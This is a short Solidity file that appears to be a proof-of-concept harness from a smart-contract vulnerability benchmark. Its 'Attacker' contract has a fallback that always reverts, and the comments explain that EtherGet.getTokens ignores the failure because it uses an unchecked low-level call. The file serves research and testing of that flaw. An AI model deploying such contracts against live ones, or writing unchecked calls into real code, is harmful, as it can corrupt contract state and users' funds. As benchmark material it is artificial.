pragma solidity ^0.4.24;
import "../dataset/unchecked_low_level_calls/0x52d2e0f9b01101a59b38a3d05c80b7618aeed984.sol";

// Benign receiver used by the honest user: it simply records that it was pinged.
contract Pinger {
    uint public count;
    function() public payable {
        count++;
    }
}

// Malicious receiver: its fallback always reverts. Because EtherGet.getTokens
// uses an unchecked low-level call, the victim never notices the failure and
// the loop completes "successfully". A fixed version that checks the return
// value of the call would revert the whole transaction.
contract Attacker {
    uint public pinged;
    function() public payable {
        pinged++;
        revert();
    }
    function attack(address etherGet, uint num) public {
        EtherGet(etherGet).getTokens(num, address(this));
    }
}
